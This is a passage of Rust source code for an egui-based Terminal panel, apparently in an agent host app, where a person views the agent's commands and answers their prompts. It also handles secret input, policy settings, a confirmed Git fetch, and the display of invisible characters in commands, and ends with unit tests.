        if transcript.is_some_and(|t| t.complete)
            || self.detailed_at.is_some_and(|t| t.elapsed() < DETAIL)
        {
            return None;
        }
        Some((id, transcript.map_or(0, |t| t.next_seq)))
    }

    /// Keeps the selection on a listed session: a waiting one first, else the newest.
    fn reselect(&mut self) {
        let listed = |id: &String| self.sessions.iter().any(|s| &s.id == id);
        if self.selected.as_ref().is_some_and(listed) {
            return;
        }
        self.selected = self
            .sessions
            .iter()
            .rev()
            .find(|s| s.status().waiting())
            .or_else(|| self.sessions.last())
            .map(|s| s.id.clone());
        self.input.clear();
    }

    /// Closes a finished session's tab (#295). A running one stays: closing it would stop
    /// the agent's command. Returns whether it closed.
    pub fn close(&mut self, id: &str) -> bool {
        let Some(at) = self.sessions.iter().position(|s| s.id == id && !s.running) else {
            return false;
        };
        let s = self.sessions.remove(at);
        self.transcripts.remove(&s.id);
        self.closed.insert((s.id, s.started_unix_ms));
        self.save_closed();
        if self.selected.as_deref() == Some(id) {
            self.selected = None;
        }
        self.reselect();
        true
    }

    /// Opens a session's sub-tab (a waiting one, from the rail).
    pub fn select(&mut self, id: &str) {
        if self.selected.as_deref() != Some(id) {
            self.selected = Some(id.to_string());
            self.input.clear();
            self.detailed_at = None;
        }
    }

    /// The most urgent session status, for the rail and strip dot.
    pub fn attention(&self) -> Option<Status> {
        let statuses = self.sessions.iter().map(SessionSummary::status);
        statuses
            .clone()
            .find(|s| *s == Status::NeedsYou)
            .or_else(|| statuses.clone().find(|s| *s == Status::Waiting))
            .or_else(|| statuses.clone().find(|s| *s == Status::Running))
    }

    /// The first session waiting on a prompt, newest first.
    pub fn waiting_session(&self) -> Option<&SessionSummary> {
        self.sessions.iter().rev().find(|s| s.status().waiting())
    }

    fn selected_session(&self) -> Option<&SessionSummary> {
        let id = self.selected.as_deref()?;
        self.sessions.iter().find(|s| s.id == id)
    }

    /// Sends `text` (or the typed input) to the selected session and clears the field.
    /// `secret`: the input was typed hidden, so the host scrubs any echo of it.
    fn send(&mut self, ctx: &egui::Context, text: Option<&str>, secret: bool) {
        let Some(id) = self.selected.clone() else {
            return;
        };
        let input = match text {
            Some(t) => t.to_string(),
            None => std::mem::take(&mut self.input),
        };
        self.input.clear();
        self.input.shrink_to_fit();
        self.detailed_at = None;
        spawn(ctx, &self.send_slot, move || {
            post(
                &format!("/{id}/input"),
                json!({ "input": input, "secret": secret }),
            )
        });
    }

    /// Follows the host's open project. A switch starts the tab over, so nothing from the
    /// last project (sessions, the policy panel and its draft) shows or saves in this one.
    /// `stored` is the app's copy of the project's policy.
    ///
    /// `None` (a status poll that failed, or no project) changes nothing: only a different
    /// project starts over.
    pub fn set_project(&mut self, id: Option<&str>, stored: Option<PolicyView>) {
        let Some(id) = id else {
            return;
        };
        if self.project.as_deref() != Some(id) {
            *self = Self {
                project: Some(id.to_string()),
                closed_store: self.closed_store.take(),
                ..Self::default()
            };
            self.load_closed();
        }
        self.stored = stored;
    }

    /// Fetch for the open project: `origin` is the URL petard-host recorded for it (shown
    /// in full before the person confirms), and `offered` says the project came from a
    /// repository URL. A changed origin closes an open confirmation.
    pub fn set_fetch_source(&mut self, origin: Option<&str>, offered: bool) {
        let origin = origin
            .map(str::trim)
            .filter(|s| s.starts_with("https://"))
            .map(str::to_string);
        let offered = offered || origin.is_some();
        if origin != self.fetch_origin || offered != self.fetch_offered {
            self.fetch_confirm = false;
            self.fetch_typed.clear();
        }
        self.fetch_offered = offered;
        self.fetch_origin = origin;
    }

    /// The person's confirmed Fetch (#1031): petard-host fetches `url` with their read
    /// token and updates only `origin/*`. Signed, so the agent cannot start it.
    fn start_fetch(&mut self, ctx: &egui::Context, url: &str, record: bool) {
        let Some(project) = self.project.clone() else {
            return;
        };
        if self.fetch_inflight {
            return;
        }
        self.fetch_inflight = true;
        self.fetch_confirm = false;
        self.fetch_message = None;
        let url = url.to_string();
        spawn(ctx, &self.fetch_slot, move || {
            fetch_request(&project, &url, record)
        });
    }

    fn poll_fetch(&mut self) {
        if let Some(res) = self.fetch_slot.lock().ok().and_then(|mut g| g.take()) {
            self.fetch_inflight = false;
            self.fetch_message = Some(match res {
                Ok(text) => (text, false),
                Err(text) => (text, true),
            });
        }
    }

    /// Keeps closed tabs in `path` (per project), so they stay closed after a restart.
    pub fn set_closed_store(&mut self, path: Option<std::path::PathBuf>) {
        self.closed_store = path;
        self.load_closed();
    }

    /// Reads this project's closed tabs from the store.
    fn load_closed(&mut self) {
        let (Some(path), Some(project)) = (&self.closed_store, &self.project) else {
            return;
        };
        if let Some(list) = read_closed_file(path).projects.remove(project) {
            self.closed.extend(list);
        }
    }

    /// Writes this project's closed tabs to the store.
    fn save_closed(&self) {
        let (Some(path), Some(project)) = (&self.closed_store, &self.project) else {
            return;
        };
        if let Err(e) = write_closed_file(path, project, &self.closed) {
            log::warn!(
                "could not save closed terminal tabs to {}: {e}",
                path.display()
            );
        }
    }

    /// A policy a person saved since the last call, for the app to keep.
    pub fn take_saved_policy(&mut self) -> Option<(String, PolicyView)> {
        self.saved_out.take()
    }

    /// Opens or closes the policy panel; opening loads what the host has.
    fn toggle_policy(&mut self, ctx: &egui::Context) {
        self.policy.open = !self.policy.open;
        self.policy.message = None;
        if self.policy.open {
            self.fetch_confirm = false;
        }
        if self.policy.open && !self.policy.inflight {
            self.policy.inflight = true;
            spawn(ctx, &self.policy.slot, || {
                (PolicyOp::Load, policy_request(None))
            });
        }
    }

    fn post_policy(&mut self, ctx: &egui::Context, op: PolicyOp, policy: &PolicyView) {
        let Some(project) = self.project.clone() else {
            self.policy.message = Some(("No project is open.".into(), true));
            return;
        };
        self.policy.inflight = true;
        let body = json!({
            "project_id": project,
            "all_prompts": policy.all_prompts,
            "phrases": policy.phrases,
        });
        spawn(ctx, &self.policy.slot, move || {
            (op, policy_request(Some(body)))
        });
    }

    fn save_policy(&mut self, ctx: &egui::Context) {
        if self.policy.inflight {
            return;
        }
        self.policy.message = None;
        let policy = PolicyView {
            all_prompts: self.policy.draft_all,
            phrases: parse_phrases(&self.policy.draft_phrases),
        };
        self.post_policy(ctx, PolicyOp::Save, &policy);
    }

    /// Whether the app's copy of the policy should go to the host: it reports none set
    /// (it restarted), the app keeps one that is not the default, nothing is in flight,
    /// and an earlier restore for this project was not refused.
    fn wants_restore(&self, policy_set: bool) -> bool {
        !policy_set
            && !self.policy.inflight
            && !self.restore_refused
            && self
                .stored
                .as_ref()
                .is_some_and(|p| *p != PolicyView::default())
    }

    /// Sends the app's copy of the policy to the host (see [`Self::wants_restore`]).
    fn restore_policy(&mut self, ctx: &egui::Context) {
        if let Some(stored) = self.stored.clone() {
            self.post_policy(ctx, PolicyOp::Restore, &stored);
        }
    }

    /// Takes a finished policy load, save or restore.
    fn poll_policy(&mut self) {
        let Some((op, res)) = self.policy.slot.lock().ok().and_then(|mut g| g.take()) else {
            return;
        };
        self.policy.inflight = false;
        match res {
            Ok(view) => {
                self.policy.draft_all = view.all_prompts;
                self.policy.draft_phrases = view.phrases_text();
                if op == PolicyOp::Save {
                    self.restore_refused = false;
                    self.policy.message = Some(("Saved for this project.".into(), false));
                    if let Some(project) = &self.project {
                        self.saved_out = Some((project.clone(), view.clone()));
                    }
                }
                self.policy.saved = Some(view);
            }
            Err(e) if op == PolicyOp::Restore => {
                // Not again every poll: a person saves it anew from the panel.
                self.restore_refused = true;
                self.policy.message = Some((
                    format!("Could not restore this project's policy: {e}"),
                    true,
                ));
            }
            Err(e) => self.policy.message = Some((e, true)),
        }
    }

    fn stop(&mut self, ctx: &egui::Context) {
        let Some(id) = self.selected.clone() else {
            return;
        };
        self.detailed_at = None;
        spawn(ctx, &self.send_slot, move || {
            post(&format!("/{id}/stop"), json!({}))
        });
    }
}

/// Bottom-bar text for a terminal output fetch that failed.
fn detail_failure(err: &str) -> String {
    let err = err.trim();
    if err.is_empty() {
        "Terminal: could not load the output".to_string()
    } else {
        format!("Terminal: could not load the output: {err}")
    }
}

/// Bottom-bar text for a terminal send or stop the host refused or never got.
fn send_failure(err: &str) -> String {
    let err = err.trim();
    if err.is_empty() {
        "Terminal: the host did not take the input".to_string()
    } else {
        format!("Terminal: {err}")
    }
}

/// A run of text with one style.
#[derive(Debug, Clone, PartialEq)]
pub struct Span {
    pub text: String,
    pub color: Color32,
    pub bold: bool,
}

fn ansi_color(code: u32) -> Option<Color32> {
    Some(match code {
        30 | 90 => palette::TEXT_MUTED,
        31 | 91 => palette::ROSE_TEXT,
        32 | 92 => palette::GREEN_TEXT,
        33 | 93 => palette::AMBER_TEXT,
        34 | 94 => palette::VIOLET_TEXT,
        35 | 95 => palette::RING_VIOLET,
        36 | 96 => palette::TEAL_TEXT,
        37 | 97 => palette::TEXT_HEADING,
        _ => return None,
    })
}

/// Quick answers for a prompt's offered choices, as `(label, input)`.
pub fn quick_choices(prompt: &str) -> Vec<(&'static str, &'static str)> {
    let lower = prompt.to_ascii_lowercase();
    if lower.contains("yes/no") {
        vec![("Yes", "yes"), ("No", "no")]
    } else if lower.contains("y/n") {
        vec![("Yes", "y"), ("No", "n")]
    } else {
        Vec::new()
    }
}

/// Case-insensitive match ranges of `needle` in `hay`, as byte offsets into `hay`. Compares
/// one lower-case character per character, so a letter whose lower case is longer (İ)
/// still matches.
pub fn find_ranges(hay: &str, needle: &str) -> Vec<std::ops::Range<usize>> {
    let fold = |c: char| c.to_lowercase().next().unwrap_or(c);
    let needle: Vec<char> = needle.chars().map(fold).collect();
    if needle.is_empty() {
        return Vec::new();
    }
    let hay_chars: Vec<(usize, char)> = hay.char_indices().map(|(i, c)| (i, fold(c))).collect();
    let mut out = Vec::new();
    let mut i = 0;
    while i + needle.len() <= hay_chars.len() {
        if needle
            .iter()
            .enumerate()
            .all(|(k, c)| hay_chars[i + k].1 == *c)
        {
            let end = hay_chars
                .get(i + needle.len())
                .map_or(hay.len(), |(at, _)| *at);
            out.push(hay_chars[i].0..end);
            i += needle.len();
        } else {
            i += 1;
        }
    }
    out
}

/// One line as a layout job, find matches highlighted.
fn line_job(line: &Line, find: &str, ink: Color32) -> LayoutJob {
    let font = FontId::monospace(12.0);
    let mut job = LayoutJob::default();
    let text = line.text();
    let ranges = find_ranges(&text, find);
    let mut at = 0;
    for span in &line.spans {
        let start = at;
        let end = at + span.text.len();
        at = end;
        let color = if span.bold {
            span.color.gamma_multiply(1.15)
        } else {
            span.color
        };
        // Cut the span where matches begin and end.
        let mut cuts = vec![start, end];
        for r in &ranges {
            for x in [r.start, r.end] {
                if x > start && x < end {
                    cuts.push(x);
                }
            }
        }
        cuts.sort_unstable();
        cuts.dedup();
        for w in cuts.windows(2) {
            let piece = &text[w[0]..w[1]];
            let hit = ranges.iter().any(|r| r.start <= w[0] && w[1] <= r.end);
            let mut fmt = TextFormat::simple(font.clone(), if hit { ink } else { color });
            if hit {
                fmt.background = palette::AMBER_TINT_HI;
            }
            job.append(piece, 0.0, fmt);
        }
    }
    if job.text.is_empty() {
        // An empty line keeps its row height.
        job.append(" ", 0.0, TextFormat::simple(font, ink));
    }
    job
}

/// Paints a status dot.
fn dot(ui: &mut Ui, color: Color32) {
    let (rect, _) = ui.allocate_exact_size(Vec2::new(8.0, 14.0), Sense::hover());
    ui.painter().circle_filled(rect.center(), 3.2, color);
}

/// Widest a session tab's title is drawn; the tooltip has the whole command.
const TAB_TITLE_MAX_W: f32 = 48.0;

/// Characters that draw nothing, or nothing of their own, so a command could hide behind
/// them: every Unicode format character (category Cf: zero-width spaces and joiners, the BOM,
/// bidi embeddings, overrides and isolates, tags), the line and paragraph separators, other
/// zero-advance fillers and selectors, and every whitespace other than the ASCII space. Also
/// `·`, which [`one_line`] uses to mark a run of spaces.
fn hides_in_text(c: char) -> bool {
    if c.is_control() || (c.is_whitespace() && c != ' ') {
        return true;
    }
    matches!(c as u32,
        0x00AD | 0x034F | 0x061C | 0x115F | 0x1160 | 0x17B4 | 0x17B5 | 0x180E | 0x3164
        | 0xFEFF | 0xFFA0 | 0x00B7
        | 0x0600..=0x0605 | 0x06DD | 0x070F | 0x0890..=0x0891 | 0x08E2
        | 0x180B..=0x180F
        | 0x200B..=0x200F | 0x2028..=0x202E | 0x2060..=0x206F
        | 0xFE00..=0xFE0F | 0xFFF0..=0xFFFB
        | 0x110BD | 0x110CD | 0x13430..=0x1343F | 0x1BCA0..=0x1BCA3 | 0x1D173..=0x1D17A
        | 0xE0000..=0xE0FFF)
}

/// A command as the status line shows it, nothing dropped and nothing hidden: what runs
/// (`VAR=value` settings, `env`, the program's directory) stays. Line breaks show as `\n`,
/// `\r` and `\t`, and every character that draws nothing ([`hides_in_text`]) as `\u{…}`, so
/// a second line or an invisible character cannot pass for something else. A run of two or
/// more spaces shows as one space and a count (`·×100`; a literal `·` is escaped), so
/// padding cannot push the rest of the command out of view.
fn one_line(command: &str) -> String {
    let mut out = String::with_capacity(command.len());
    let mut chars = command.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            ' ' => {
                let mut run = 1;
                while chars.next_if_eq(&' ').is_some() {
                    run += 1;
                }
                if run == 1 {
                    out.push(' ');
                } else {
                    out.push_str(&format!(" \u{b7}\u{d7}{run} "));
                }
            }
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if hides_in_text(c) => out.push_str(&format!("\\u{{{:x}}}", c as u32)),
            c => out.push(c),
        }
    }
    out
}

/// Most lines the command takes in the status area before it ends in `…` (the tooltip has
/// it all).
const COMMAND_MAX_ROWS: usize = 3;

/// A session's tab title (the tabs only; the status line shows the whole command): its command from the program on (leading `VAR=value` settings
/// and `env` dropped, the program without its directory), on one line.
fn tab_title(command: &str) -> String {
    let words: Vec<&str> = command.split_whitespace().collect();
    let is_setting = |w: &str| {
        w.split_once('=').is_some_and(|(k, _)| {
            !k.is_empty() && k.chars().all(|c| c == '_' || c.is_ascii_alphanumeric())
        })
    };
    let base = |w: &str| w.rsplit('/').next().unwrap_or(w).to_string();
    let start = words
        .iter()
        .position(|w| !is_setting(w) && base(w) != "env")
        .unwrap_or(0);
    let mut out: Vec<String> = Vec::with_capacity(words.len());
    for (i, w) in words.iter().enumerate().skip(start) {
        out.push(if i == start {
            base(w)
        } else {
            (*w).to_string()
        });
    }
    out.join(" ")
}

/// The session tabs in the Terminal header, newest first, in the kit's one-row tab strip.
/// Each tab is a status dot and a short title (the whole command in the tooltip); on a
/// finished session the dot turns into a close icon while the tab is hovered or selected.
/// Middle-click also closes. The selected tab scrolls into view when it changes.
fn session_tabs(ui: &mut Ui, t: &Tokens, state: &mut TerminalTabState) {
    if state.sessions.is_empty() {
        return;
    }
    let mut pick = None;
    let mut close = None;
    let height = shell::CONTROL_HEIGHT;
    shell::themed_tab_strip(
        ui,
        "terminal_session_tabs",
        height,
        Some(t.bg_island),
        |ui| {
            ui.spacing_mut().item_spacing.x = 2.0;
            let mut active = None;
            for s in state.sessions.iter().rev() {
                let selected = state.selected.as_deref() == Some(s.id.as_str());
                let hint = if s.running {
                    "Stop it to close its tab"
                } else {
                    "Middle-click or the close icon closes it"
                };
                let tab = shell::themed_tab(
                    ui,
                    t,
                    selected,
                    &tab_title(&s.command),
                    s.status().color(),
                    !s.running,
                    TAB_TITLE_MAX_W,
                );
                let resp =
                    tab.tab
                        .on_hover_text(format!("{}\n{}. {hint}", s.command, s.status().label()));
                if tab.close.is_some_and(|c| c.clicked()) || resp.middle_clicked() {
                    close = Some(s.id.clone());
                } else if resp.clicked() {
                    pick = Some(s.id.clone());
                }
                let row = resp;
                if selected {
                    active = Some((
                        egui::Id::new(("terminal_tab", &s.id, s.started_unix_ms)),
                        row.rect,
                    ));
                }
            }
            active
        },
    );
    if let Some(id) = close {
        state.close(&id);
    } else if let Some(id) = pick {
        state.select(&id);
    }
}

/// The Terminal's own controls in the dock header: the session tabs after the title, and
/// the settings gear (the prompt policy) before Expand.
pub fn header_controls(
    ui: &mut Ui,
    t: &Tokens,
    state: &mut TerminalTabState,
    slot: crate::dock::DockHeaderSlot,
) {
    match slot {
        crate::dock::DockHeaderSlot::Middle => session_tabs(ui, t, state),
        crate::dock::DockHeaderSlot::Trailing => {
            let open = state.policy.open;
            let gear = shell::themed_icon_button(ui, t, SETTINGS_LABEL, true, |p, c, ink| {
                crate::icons::paint_settings_gear(p, c, if open { shell::ACCENT } else { ink });
            });
            if gear.clicked() {
                state.toggle_policy(&ui.ctx().clone());
            }
        }
    }
}

pub fn show(ui: &mut Ui, t: &Tokens, state: &mut TerminalTabState) {
    policy_window(&ui.ctx().clone(), t, state);
    if state.sessions.is_empty() {
        ui.add_space(8.0);
        ui.label(
            RichText::new("No terminal sessions yet.")
                .size(13.0)
                .color(t.ink),
        );
        ui.add_space(6.0);
        ui.label(
            RichText::new(
                "Commands the agent runs show here live. When one waits for input, answer it here.",
            )
            .size(12.0)
            .color(t.muted),
        );
        if let Some(e) = &state.error {
            ui.add_space(6.0);
            ui.label(RichText::new(e).size(11.5).color(t.muted));
        }
        ui.add_space(16.0);
        ui.horizontal(|ui| fetch_button(ui, t, state));
        fetch_line(ui, t, state);
        fetch_confirm_panel(ui, t, state);
        return;
    }

    let Some(session) = state.selected_session().cloned() else {
        return;
    };
    let status = session.status();
    let ctx = ui.ctx().clone();

    // The status line: exit status on the left; the session's actions (and the project's
    // Fetch) on the right. The command goes on its own lines below.
    let row = Vec2::new(ui.available_width(), shell::CONTROL_HEIGHT);
    ui.allocate_ui_with_layout(row, Layout::left_to_right(Align::Center), |ui| {
        ui.spacing_mut().item_spacing.x = 4.0;
        dot(ui, status.color());
        ui.label(
            RichText::new(status.label())
                .size(12.0)
                .color(status.color()),
        );
        ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
            if widgets::themed_ghost_button(ui, t, "Clear", true)
                .on_hover_text("Clear this view (the session keeps its output)")
                .clicked()
            {
                state
                    .transcript_for(&session.id, session.started_unix_ms)
                    .clear_view();
            }
            if widgets::themed_ghost_button(ui, t, "Copy", true)
                .on_hover_text("Copy the shown output")
                .clicked()
            {
                let text = state
                    .transcripts
                    .get(&session.id)
                    .map(Transcript::plain_text)
                    .unwrap_or_default();
                ui.ctx().copy_text(text);
            }
            if widgets::themed_ghost_button(ui, t, "Find", true)
                .on_hover_text("Find in output (Ctrl+F)")
                .clicked()
            {
                state.find_open = !state.find_open;
            }
            fetch_button(ui, t, state);
            if session.running
                && widgets::themed_button(ui, t, "Stop", ButtonVariant::Danger, true)
                    .on_hover_text("Stop the command and everything it started")
                    .clicked()
            {
                state.stop(&ctx);
            }
        });
    });
    // The command on its own lines under the status: it wraps (up to COMMAND_MAX_ROWS, then
    // `…`), so all of it shows, not only its start.
    let mut job = egui::text::LayoutJob::single_section(
        format!("$ {}", one_line(&session.command)),
        egui::TextFormat::simple(FontId::monospace(11.5), t.muted),
    );
    job.wrap = egui::text::TextWrapping {
        max_width: ui.available_width().max(40.0),
        max_rows: COMMAND_MAX_ROWS,
        break_anywhere: true,
        overflow_character: Some('\u{2026}'),
    };
    let galley = ui.fonts(|f| f.layout_job(job));
    ui.add(egui::Label::new(galley).selectable(false))
        .on_hover_text(format!("$ {}\n{}", session.command, session.cwd));
    fetch_line(ui, t, state);
    fetch_confirm_panel(ui, t, state);

    let hovered = ui.ui_contains_pointer();
    if hovered && ui.input(|i| i.modifiers.command && i.key_pressed(egui::Key::F)) {
        state.find_open = true;
    }
    let find = if state.find_open {
        state.find.clone()
    } else {
        String::new()
    };
    // Counted as output arrives: only new lines are searched.
    let matches = {
        let empty = Transcript::default();
        let tr = state.transcripts.get(&session.id).unwrap_or(&empty);
        let key = format!("{}@{}", session.id, session.started_unix_ms);
        tr.update_find_count(&key, &find, &mut state.find_count);
        state.find_count.total
    };
    if state.find_open {
        ui.add_space(4.0);
        ui.horizontal(|ui| {
            let w = (ui.available_width() - 90.0).max(120.0);
            shell::themed_search_input(
                ui,
                t,
                "terminal_find",
                &mut state.find,
                "Find in output",
                w,
            );
            if !state.find.is_empty() {
                let text = match matches {
                    1 => "1 match".to_string(),
                    n => format!("{n} matches"),
                };
                ui.label(RichText::new(text).size(11.5).color(t.muted));
            }
        });
    }
    ui.add_space(6.0);

    // Output, pinned to the bottom while new output arrives. Only the rows in view are
    // laid out, so a long log costs no more per frame than a short one.
    // The answer area is measured as it is drawn (its prompt lines wrap with the dock's
    // width); until then a generous guess keeps it on screen.
    let input_h = if !session.running {
        0.0
    } else if state.answer_h > 0.0 {
        state.answer_h + ANSWER_BOTTOM_PAD
    } else {
        120.0
    };
    let empty = Transcript::default();
    let transcript = state
        .transcripts
        .get(&session.id)
        .filter(|t| t.started_unix_ms == session.started_unix_ms)
        .unwrap_or(&empty);
    if transcript.truncated {
        ui.label(
            RichText::new("Older output was dropped.")
                .size(11.0)
                .color(t.muted),
        );
    }
    // The answer block is pinned to the bottom first; the output takes what is left.
    let avail = ui.available_rect_before_wrap();
    let answer_top = (avail.bottom() - input_h).max(avail.top());
    let answer_rect = egui::Rect::from_min_max(egui::pos2(avail.left(), answer_top), avail.max);
    let out_h = (answer_top - avail.top()).max(0.0);
    let lines = transcript.visible();
    let row_h = ui.fonts(|f| f.row_height(&FontId::monospace(12.0)));
    let stick = !state.autoscrolling;
    let mut autoscrolling = false;
    egui::Frame::NONE
        .fill(palette::INSET_BG)
        .corner_radius(palette::R_CTRL)
        .inner_margin(egui::Margin::symmetric(8, 6))
        .show(ui, |ui| {
            ui.set_width(ui.available_width());
            if lines.is_empty() {
                ui.label(RichText::new("No output yet.").size(12.0).color(t.muted));
                return;
            }
            let out = egui::ScrollArea::both()
                .id_salt(("terminal_output", &session.id))
                .max_height((out_h - 12.0).max(0.0))
                .auto_shrink([false, false])
                // Middle-click autoscroll moves the offset itself: sticking would snap it back.
                .stick_to_bottom(stick)
                .show_rows(ui, row_h, lines.len(), |ui, rows| {
                    ui.spacing_mut().item_spacing.y = 0.0;
                    for line in &lines[rows] {
                        ui.add(
                            egui::Label::new(line_job(line, &find, t.ink))
                                .selectable(true)
                                .extend(),
                        );
                    }
                });
            autoscrolling = crate::shell::middle_autoscroll(ui, &out);
        });
    state.autoscrolling = autoscrolling;

    if !session.running {
        return;
    }
    let answer = egui::UiBuilder::new().max_rect(answer_rect);
    ui.scope_builder(answer, |ui| answer_block(ui, t, state, &session, status));
}

/// The prompt, the answer input with Enter and Send, and quick answers, under the output of
/// a running session. Records its height for the next frame's layout.
fn answer_block(
    ui: &mut Ui,
    t: &Tokens,
    state: &mut TerminalTabState,
    session: &SessionSummary,
    status: Status,
) {
    let ctx = ui.ctx().clone();
    let answer_top = ui.cursor().top();
    ui.add_space(10.0);
    // The prompt and how to answer it.
    let secret = session.needs_human.as_deref() == Some("secret");
    match (&session.prompt, status) {
        (Some(prompt), Status::NeedsYou | Status::Waiting) => {
            ui.label(
                RichText::new(format!("Waiting for input: {prompt}"))
                    .size(11.5)
                    .color(palette::AMBER_TEXT),
            );
            let why = match session.needs_human.as_deref() {
                Some("secret") => "Only you can answer a secret. What you type is not kept.",
                Some("host_key") => "Only you can accept a host key.",
                Some("destructive") => "Only you can confirm this.",
                _ => "",
            };
            if !why.is_empty() {
                ui.label(RichText::new(why).size(11.5).color(t.muted));
            }
        }
        _ => {
            ui.label(
                RichText::new("Type a line to send to the command's input.")
                    .size(11.5)
                    .color(t.muted),
            );
        }
    }
    ui.add_space(6.0);
    let mut send: Option<Option<&'static str>> = None;
    // One row: the answer, then Enter (an empty line) and Send.
    ui.horizontal(|ui| {
        let hide = state.hide_input || secret;
        let buttons_w = ANSWER_BUTTONS_W + ui.spacing().item_spacing.x * 2.0;
        let w = (ui.available_width() - buttons_w).max(96.0);
        let placeholder = if hide {
            "Secret (hidden, not kept)"
        } else {
            "Input"
        };
        let resp = widgets::themed_text_input(
            ui,
            t,
            ("terminal_input", &session.id),
            &mut state.input,
            TextInputOptions::new(placeholder, w)
                .password(hide)
                .monospace(true),
        );
        if resp.text_response.lost_focus() && ui.input(|i| i.key_pressed(egui::Key::Enter)) {
            send = Some(None);
        }
        if widgets::themed_secondary_button(ui, t, "Enter", true)
            .on_hover_text("Send an empty line")
            .clicked()
        {
            send = Some(Some(""));
        }
        if widgets::themed_button(ui, t, "Send", ButtonVariant::Primary, true)
            .on_hover_cursor(CursorIcon::PointingHand)
            .clicked()
        {
            send = Some(None);
        }
    });
    // Quick answers (Yes / No) and Hide input, only when there are any.
    let choices = session
        .prompt
        .as_deref()
        .map(quick_choices)
        .unwrap_or_default();
    if !choices.is_empty() || !secret {
        ui.add_space(6.0);
        ui.horizontal(|ui| {
            for (label, input) in choices {
                if widgets::themed_secondary_button(ui, t, label, true).clicked() {
                    send = Some(Some(input));
                }
            }
            if !secret {
                widgets::themed_checkbox(ui, t, &mut state.hide_input, "Hide input");
            }
        });
    }
    let answer_h = ui.cursor().top() - answer_top;
    if (answer_h - state.answer_h).abs() > 0.5 {
        state.answer_h = answer_h;
        ctx.request_repaint();
    }
    if let Some(text) = send {
        // A quick answer (Yes, No, Enter) is not a secret.
        let hidden = text.is_none() && (state.hide_input || secret);
        state.send(&ctx, text, hidden);
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// #1031: Fetch is offered for a repository project, its origin is the one petard-host
    /// recorded, and its answer reads plainly.
    #[test]
    fn fetch_is_offered_for_https_and_its_answer_reads_plainly() {
        let mut tab = TerminalTabState::default();
        tab.set_project(Some("p"), None);
        tab.set_fetch_source(Some("https://github.com/o/r"), false);
        assert!(tab.fetch_offered);
        assert_eq!(tab.fetch_origin.as_deref(), Some("https://github.com/o/r"));
        tab.set_fetch_source(None, true);
        assert!(tab.fetch_offered, "a repository project with no record");
        assert_eq!(tab.fetch_origin, None);
        for other in [None, Some("upload.zip"), Some("http://x/r"), Some("")] {
            tab.set_fetch_source(other, false);
            assert!(!tab.fetch_offered, "{other:?}");
            assert_eq!(tab.fetch_origin, None, "{other:?}");
        }
        // The confirmation stays open across frames while nothing changes.
        tab.set_fetch_source(Some("https://github.com/o/r"), true);
        tab.fetch_confirm = true;
        tab.set_fetch_source(Some("https://github.com/o/r"), true);
        assert!(tab.fetch_confirm);
        tab.set_fetch_source(Some("https://github.com/o/other"), true);
        assert!(!tab.fetch_confirm, "a changed origin closes it");

        assert_eq!(
            typed_url("  https://github.com/o/r "),
            Some("https://github.com/o/r")
        );
        for bad in [
            "",
            "https://",
            "http://github.com/o/r",
            "github.com/o/r",
            "https://a b",
        ] {
            assert_eq!(typed_url(bad), None, "{bad:?}");
        }

        let ok = json!({
            "ok": true, "branches": 3,
            "updated": [{ "ref": "refs/remotes/origin/main" }], "removed": ["old"]
        });
        assert_eq!(
            fetch_summary(200, &ok).unwrap(),
            "Fetched 3 branches: 1 updated, 1 removed in origin/*"
        );
        let same = json!({ "ok": true, "branches": 1, "updated": [], "removed": [] });
        assert_eq!(
            fetch_summary(200, &same).unwrap(),
            "Fetched 1 branch: origin/* is up to date"
        );
        let refused = json!({ "ok": false, "error": "the project is not a git repository" });
        assert_eq!(
            fetch_summary(409, &refused).unwrap_err(),
            "Fetch failed: the project is not a git repository"
        );
        assert_eq!(
            fetch_summary(401, &Value::Null).unwrap_err(),
            "Fetch failed: HTTP 401"
        );
    }

    /// #1031: the confirmation shows the recorded URL in full before anything is sent; with
    /// no record it asks the person to type one and offers nothing to click until they do.
    #[test]
    fn the_fetch_confirmation_shows_the_full_url_or_asks_for_one() {
        use crate::widgets::overlay_test::{context, input, texts};
        let long = format!("https://github.com/{}/{}", "o".repeat(60), "r".repeat(60));
        let frame = |tab: &mut TerminalTabState| {
            let ctx = context();
            let mut out = None;
            for _ in 0..2 {
                out = Some(ctx.run(input(520.0, 400.0), |ctx| {
                    egui::CentralPanel::default().show(ctx, |ui| {
                        fetch_confirm_panel(ui, &Tokens::default(), tab);
                    });
                }));
            }
            texts(&out.unwrap()).join("\n")
        };
        let mut tab = TerminalTabState::default();
        tab.set_project(Some("p"), None);
        tab.set_fetch_source(Some(&long), true);
        assert_eq!(frame(&mut tab), "", "closed until Fetch is clicked");
        tab.fetch_confirm = true;
        let shown = frame(&mut tab);
        assert!(shown.contains("Fetch from"), "{shown}");
        assert!(
            shown.replace('\n', "").contains(&long),
            "the whole URL is on screen: {shown}"
        );
        assert!(shown.contains("Cancel"), "{shown}");

        tab.set_fetch_source(None, true);
        tab.fetch_confirm = true;
        let shown = frame(&mut tab);
        assert!(shown.contains("no record"), "{shown}");
        assert!(!shown.contains("Fetch from"), "{shown}");
        assert_eq!(tab.fetch_typed, "", "nothing is filled in for the person");
        assert_eq!(typed_url(&tab.fetch_typed), None);
    }

    #[test]
    fn a_failed_send_goes_to_the_bottom_bar_not_the_tab() {
        let ctx = egui::Context::default();
        let mut tab = TerminalTabState {
            listed_at: Some(Instant::now()), // no list fetch in a unit test
            ..TerminalTabState::default()
        };
        *tab.send_slot.lock().unwrap() = Some(Err("409 session ended".into()));
        tab.poll(&ctx, true);
        assert_eq!(tab.error, None, "not painted in the tab");
        assert_eq!(
            send_failure("409 session ended"),
            "Terminal: 409 session ended"
        );
        assert_eq!(
            send_failure("  "),
            "Terminal: the host did not take the input"
        );
    }

    /// #984: one failed list poll keeps the tabs and the selection.
    #[test]
    fn a_failed_list_poll_keeps_the_last_sessions() {
        let ctx = egui::Context::default();
        let mut tab = TerminalTabState {
            listed_at: Some(Instant::now()), // no list fetch in a unit test
            ..TerminalTabState::default()
        };
        let mut a = summary(false, false, None);
        a.id = "t1".into();
        let mut b = summary(true, false, None);
        b.id = "t2".into();
        *tab.list_slot.lock().unwrap() = Some(Ok((vec![a.clone(), b.clone()], true)));
        tab.poll(&ctx, false);
        tab.select("t1");
        assert_eq!(tab.sessions.len(), 2);
        *tab.list_slot.lock().unwrap() = Some(Err("connection reset".into()));
